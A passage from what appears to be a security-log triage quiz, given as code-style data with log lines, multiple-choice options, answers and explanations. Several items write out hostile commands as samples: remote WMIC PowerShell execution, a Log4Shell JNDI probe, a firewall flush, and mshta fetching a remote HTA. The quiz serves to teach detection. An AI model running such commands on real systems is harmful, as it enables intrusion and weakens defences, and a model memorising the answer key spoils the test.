      log: `action=managed_challenge rule="HTTP DDoS Attack Protection" requests_per_second=48200 target_uri="/api/v1/search"`,
      options: [
        "Layer 7 HTTP Flood DDoS Mitigated at Edge",
        "Normal Single-User Page Refresh",
        "Internal Database Backup Sync",
        "Valid Webhook Delivery"
      ],
      answer: "Layer 7 HTTP Flood DDoS Mitigated at Edge",
      why: "48,200 requests/second hitting a resource-intensive search endpoint is an application-layer DDoS flood."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\wbem\\WMIC.exe | CommandLine=wmic /node:10.10.4.22 process call create "powershell.exe -enc ..."`,
      options: [
        "Remote Process Execution via WMIC (Lateral Movement)",
        "Normal Windows System Restore Point Creation",
        "Local Disk Defragmentation Schedule",
        "Standard Outlook Spellcheck Launch"
      ],
      answer: "Remote Process Execution via WMIC (Lateral Movement)",
      why: "Using 'wmic /node:<IP> process call create' launches encoded PowerShell remotely on another workstation."
    },
    {
      source: "Linux /var/log/syslog",
      log: `Dec 20 06:25:01 web01 CRON[11022]: (root) CMD (test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily ))`,
      options: [
        "Normal Debian/Ubuntu Daily Maintenance Cron Execution",
        "Unauthorized Rootkit Persistence Script",
        "Active Reverse Shell Callback",
        "Kernel Panic Memory Dump"
      ],
      answer: "Normal Debian/Ubuntu Daily Maintenance Cron Execution",
      why: "Standard built-in '/etc/crontab' line that runs daily maintenance scripts at 6:25 AM."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=GetSecretValue | secretId=prod/stripe/live_api_key | userIdentity.arn=arn:aws:iam::123456789012:role/ecs-payment-task | sourceIPAddress=10.0.12.8`,
      options: [
        "Normal Microservice Fetching Its Own API Secret at Startup",
        "External Attacker Dumping All Secrets Manager Keys",
        "Public S3 Bucket Exposure",
        "CloudTrail Logging Tampering"
      ],
      answer: "Normal Microservice Fetching Its Own API Secret at Startup",
      why: "The production payment ECS task role retrieving its own Stripe secret from an internal private IP is expected behavior."
    },
    {
      source: "Web Access Log",
      log: `45.95.147.20 - - [20/Dec/2026:18:40:12 +0000] "GET / HTTP/1.1" 200 9412 "-" "\${jndi:dns://canary.interact.sh/a}"`,
      options: [
        "Log4j / JNDI Vulnerability Scanning Probe",
        "Normal Safari Browser Homepage Visit",
        "Valid RSS Feed Reader Request",
        "Routine CDN Cache Warmup"
      ],
      answer: "Log4j / JNDI Vulnerability Scanning Probe",
      why: "Injecting '${jndi:dns://...}' into the User-Agent header tests whether the server is vulnerable to Log4Shell."
    },
    {
      source: "Windows Security Event Log (ID 4732)",
      log: `EventID=4732 | SubjectUserName=CORP\\helpdesk01 | MemberName=CN=j.doe,CN=Users,DC=corp,DC=local | TargetUserName=Administrators`,
      options: [
        "User Added to Local Administrators Group",
        "Normal Printer Queue Pause",
        "User Changing Screen Resolution",
        "Routine Windows Time Sync"
      ],
      answer: "User Added to Local Administrators Group",
      why: "Event ID 4732 tracks additions to security-enabled local groups such as 'Administrators'."
    },
    {
      source: "Zeek SMTP Log",
      log: `mailfrom=ceo-urgent@micros0ft-support.com rcptto=payroll@company.com subject="Urgent Wire Transfer" attachment=invoice.iso`,
      options: [
        "Spoofed Domain BEC + Malicious ISO Attachment Delivery",
        "Normal Internal Payroll Approval",
        "Routine SaaS Billing Receipt",
        "Automated Calendar Invite"
      ],
      answer: "Spoofed Domain BEC + Malicious ISO Attachment Delivery",
      why: "Typosquatted sender domain paired with a disk image ('.iso') attachment is high-confidence malware/BEC."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734742001.12:3091): comm="iptables" a0="-F" uid=0`,
      options: [
        "Flushing All Host Firewall Rules (Impair Defenses)",
        "Normal SSH Key Login",
        "Routine Disk Usage Check",
        "Standard DNS Resolver Lookup"
      ],
      answer: "Flushing All Host Firewall Rules (Impair Defenses)",
      why: "Running 'iptables -F' wipes all active Linux firewall rules, exposing previously filtered ports."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=d.vance | LogonType=3 | AuthenticationPackageName=NTLM | KeyLength=0 | SourceNetworkAddress=10.10.8.14`,
      options: [
        "Potential Pass-the-Hash Lateral Movement (NTLM Network Logon with KeyLength 0)",
        "Normal Interactive SmartCard Login",
        "Routine Windows Update Reboot",
        "Local Screensaver Unlock"
      ],
      answer: "Potential Pass-the-Hash Lateral Movement (NTLM Network Logon with KeyLength 0)",
      why: "LogonType 3 using NTLM (instead of Kerberos) with KeyLength=0 from a peer workstation is a classic Pass-the-Hash indicator."
    },
    {
      source: "Kubernetes Audit Log",
      log: `verb=create resource=pods/exec namespace=production name=api-pod-7f9a user=admin@company.com command=["/bin/sh"]`,
      options: [
        "Interactive Shell Opened Inside Production Container",
        "Normal Container Health Probe",
        "Automated Image Pull from Registry",
        "Routine Horizontal Pod Scale-Down"
      ],
      answer: "Interactive Shell Opened Inside Production Container",
      why: "'pods/exec' launching '/bin/sh' inside a live production container warrants verification to ensure authorized debugging vs. compromise."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=10.10.1.25 DST=224.0.0.251 PROTO=UDP SPT=5353 DPT=5353 ACTION=ALLOW BYTES=118`,
      options: [
        "Normal Multicast DNS (mDNS / Bonjour) Local Service Discovery",
        "External C2 Data Exfiltration",
        "Inbound SQL Injection Attack",
        "BGP Route Hijack"
      ],
      answer: "Normal Multicast DNS (mDNS / Bonjour) Local Service Discovery",
      why: "UDP port 5353 to multicast group 224.0.0.251 is standard local mDNS discovery used by macOS/Windows/printers."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS | Principal: arn:aws:sts::123456789012:assumed-role/WebServerRole | RemoteIP: 91.132.44.10`,
      options: [
        "Stolen EC2 Instance Role Credentials Used Outside AWS Infrastructure",
        "Normal EC2 Instance Talking to S3 in Same Region",
        "Routine CloudWatch Log Delivery",
        "Scheduled RDS Snapshot Backup"
      ],
      answer: "Stolen EC2 Instance Role Credentials Used Outside AWS Infrastructure",
      why: "Temporary EC2 role credentials should only ever be used from inside AWS; seeing them used from an external IP proves SSRF/credential theft."
    },
    {
      source: "Web Access Log",
      log: `10.0.1.99 - - [20/Dec/2026:16:00:00 +0000] "GET /favicon.ico HTTP/1.1" 200 1150 "https://company.com" "Mozilla/5.0"`,
      options: [
        "Normal Browser Website Icon Request",
        "Web Shell Command Execution",
        "Cross-Site Scripting Payload",
        "Directory Brute-Force Attack"
      ],
      answer: "Normal Browser Website Icon Request",
      why: "Browsers automatically request '/favicon.ico' when loading any web page."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\mshta.exe | CommandLine=mshta.exe http://198.51.100`,
      options: [
        "LOLBin Execution of Remote Malicious HTML Application (HTA)",
        "Normal Microsoft Word Document Save",
        "Routine Windows Defender Update",
        "Standard PDF Printer Spooling"
      ],
      answer: "LOLBin Execution of Remote Malicious HTML Application (HTA)",
      why: "'mshta.exe' fetching and executing a remote '.hta' file over HTTP is a classic Living-off-the-Land malware execution vector."
    }
  ],
